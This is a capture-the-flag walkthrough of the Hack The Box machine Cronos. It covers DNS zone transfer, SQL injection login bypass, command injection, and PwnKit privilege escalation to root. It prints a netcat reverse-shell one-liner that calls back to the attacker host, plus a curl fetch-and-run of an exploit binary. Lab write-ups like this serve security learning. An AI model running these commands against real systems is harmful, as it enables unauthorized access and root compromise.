
# Hack The Box -- Cronos
![](images/0.png)
## Machine Information

  Information            Details
  ---------------------- -----------------------------------
  Machine Name           Cronos
  Target IP              `10.129.227.211`
  Attacker IP            `10.22.5.84/24`
  Attacker Username      `iamwhoiam`
  Attacker Hostname      `stp369`
  Operating System       Linux
  Initial Access         SQL Injection & Command Injection
  Privilege Escalation   PwnKit (CVE-2021-4034)

------------------------------------------------------------------------

## 1. Enumeration

The first step was to identify the open ports and services running on
the target machine. We performed an Nmap scan with default scripts and
service version detection.

**Attacker Machine:**

``` bash
iamwhoiam@stp369:~$ nmap -sC -sV -oN cronos.nmap 10.129.227.211
```

The scan revealed three open ports:

  Port   Service   Version
  ------ --------- --------------------
  22     SSH       OpenSSH 7.2p2
  53     DNS       ISC BIND 9.10.3-P4
  80     HTTP      Apache 2.4.18

Port 80 was running an Apache web server, while port 53 indicated that a
DNS service was also available.

### 1.1 Configuring the Hosts File

When we accessed the target through its IP address, the default Apache
page was displayed.

Since DNS was running on the target, we suspected that the web server
might use virtual host routing. We added the target hostname to our
local hosts file.

``` bash
iamwhoiam@stp369:~$ sudo nano /etc/hosts
```

Added the following entry:

``` text
10.129.227.211    cronos.htb
```


After saving the changes, we accessed `http://cronos.htb` and found the
Cronos website.

### 1.2 Directory Enumeration

The website contained several links related to Laravel, a PHP web
application framework.

To discover additional directories and hidden endpoints, we used
Gobuster.

``` bash
iamwhoiam@stp369:~$ gobuster dir -u http://cronos.htb/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

The scan identified `/server-status`, but accessing it returned an HTTP
403 Forbidden response.

------------------------------------------------------------------------

## 2. DNS Enumeration

Since DNS was available on port 53, we checked whether the server
allowed an unauthorized DNS zone transfer.

We used the `dig` command with the AXFR option.

``` bash
iamwhoiam@stp369:~$ dig axfr @10.129.227.211 cronos.htb
```
![](images/2.png)
The zone transfer was successful and returned several DNS records,
including:

``` text
cronos.htb
admin.cronos.htb
ns1.cronos.htb
www.cronos.htb
```

The most interesting discovery was `admin.cronos.htb`, which appeared to
host an administrative interface.

We added the discovered hostnames to our `/etc/hosts` file.

``` bash
iamwhoiam@stp369:~$ sudo nano /etc/hosts
```
![](images/3.png)
Updated entries:

``` text
10.129.227.211    cronos.htb
10.129.227.211    admin.cronos.htb
10.129.227.211    ns1.cronos.htb
10.129.227.211    www.cronos.htb
```

We then visited `http://admin.cronos.htb` and found an administrative
login page.

------------------------------------------------------------------------

## 3. Exploiting the Login Page -- SQL Injection

After discovering the administrative login page, we investigated whether
the authentication mechanism was vulnerable to SQL injection.

First, we intercepted the login request and saved it locally as
`login.req`.

We then passed the captured request to SQLMap for automated testing.

``` bash
iamwhoiam@stp369:~$ sqlmap -r login.req
```

During testing, SQLMap identified that the `username` POST parameter was
vulnerable to SQL injection. It also detected a redirect to:

``` text
http://admin.cronos.htb/welcome.php
```
![](images/5.png)
![](images/6.png)
This indicated that the authentication mechanism could potentially be
bypassed.

We tested the vulnerability by manipulating the username parameter with
a basic SQL injection payload. The injection succeeded, allowing us to
bypass the login page and access the administrative dashboard.

------------------------------------------------------------------------

## 4. Command Injection -- Initial Access

After entering the administrative dashboard, we discovered a network
diagnostic tool that provided functionality similar to `ping` and
`traceroute`.

These features appeared to execute system commands on the server. We
investigated whether the input fields were vulnerable to command
injection.

To test this, we appended an additional command using a semicolon:

``` text
; whoami
```

The application returned:

``` text
www-data
```
![](images/8.png)
This confirmed that we had command execution on the target machine with
the privileges of the `www-data` account.

### 4.1 Obtaining a Reverse Shell

To obtain a remote shell, we used a named-pipe-based Netcat reverse
shell.

First, we started a listener on our attacker machine.

**Attacker Machine:**

``` bash
iamwhoiam@stp369:~$ nc -lvnp 369
```

Next, we injected the following command through the vulnerable input
field on the target website.

**Target Command:**

``` bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.22.5.84 369 > /tmp/f
```

Once the command executed, our attacker machine received an incoming
connection.

**Attacker Machine:**

``` text
iamwhoiam@stp369:~$ nc -lvnp 369

Ncat: Listening on :::369
Ncat: Listening on 0.0.0.0:369
Ncat: Connection from 10.129.227.211.
Ncat: Connection from 10.129.227.211:36196.
```

We successfully established a reverse shell. The initial shell was
running as `www-data`.

``` bash
www-data@cronos:/var/www/admin$
```
![](images/9.png)
------------------------------------------------------------------------

## 5. Privilege Escalation -- PwnKit (CVE-2021-4034)
![](images/10.png)
![](images/11.png)
After obtaining initial access, the next objective was to escalate our
privileges from `www-data` to root.

For this, we used **PwnKit**, an exploit associated with CVE-2021-4034.
PwnKit targets a privilege escalation vulnerability in Polkit's `pkexec`
utility.

### 5.1 Downloading the Exploit

We downloaded the PwnKit exploit onto our attacker machine using `curl`.

**Attacker Machine:**

``` bash
iamwhoiam@stp369:~$ curl -fsSL https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -o PwnKit
```

After downloading the exploit, we started a Python HTTP server to
transfer the file to the target machine.

``` bash
iamwhoiam@stp369:~$ sudo python3 -m http.server 8000
```

The HTTP server was now listening on port 8000.

### 5.2 Transferring PwnKit to the Target

We switched back to our reverse shell and moved to the `/tmp` directory.

``` bash
www-data@cronos:/var/www/admin$ cd /tmp
```

Using `curl`, we downloaded the exploit from our attacker machine.

``` bash
www-data@cronos:/tmp$ curl http://10.22.5.84:8000/PwnKit -o PwnKit
```

After the download completed, we granted execution permissions to the
file.

``` bash
www-data@cronos:/tmp$ chmod +x PwnKit
```


### 5.3 Executing the Exploit

With the exploit transferred and permissions configured, we executed it.

``` bash
www-data@cronos:/tmp$ ./PwnKit
```

We then checked our current identity.

``` bash
root@cronos:/tmp# id
```

The successful privilege escalation provided us with root-level access
to the target machine.

------------------------------------------------------------------------

## 6. Retrieving the Root Flag

After obtaining root privileges, we navigated to the `/root` directory
to locate the root flag.

``` bash
root@cronos:/tmp# ls /root
```
![](images/12.png)

We displayed the contents of the root flag:

``` bash
root@cronos:/tmp# cat /root/root.txt
```

To confirm our privileges and identify the compromised machine, we
executed:

``` bash
root@cronos:/tmp# whoami
root@cronos:/tmp# hostname
root@cronos:/tmp# ifconfig
```

The output confirmed that we had obtained root access on Cronos.

------------------------------------------------------------------------

## 7. Flags

The following flags were retrieved during the assessment.

  Flag         Status
  ------------ ----------
  `user.txt`   Obtained
  `root.txt`   Obtained

------------------------------------------------------------------------
![](images/13.png)
## 8. Conclusion

The Cronos machine demonstrated several common web application and Linux
security vulnerabilities.

During this assessment, we:

1.  Identified running services through Nmap enumeration.
2.  Discovered virtual hosts using DNS zone transfer.
3.  Identified an SQL injection vulnerability in the administrative
    login page.
4.  Bypassed authentication and accessed the administrative dashboard.
5.  Exploited command injection to execute commands remotely.
6.  Established a reverse shell as `www-data`.
7.  Used PwnKit (CVE-2021-4034) to escalate privileges to root.
8.  Retrieved the root flag.

This exercise highlights the importance of secure SQL query handling,
proper input validation, restricting DNS zone transfers, and keeping
system components updated to prevent privilege escalation
vulnerabilities.

------------------------------------------------------------------------

**Technical note:** The original Cronos machine was retired in 2017,
while PwnKit (CVE-2021-4034) was disclosed in 2021. Verify that this
privilege-escalation method actually works on your target before
treating it as the confirmed path. The actual flag values were not
provided in the source material.
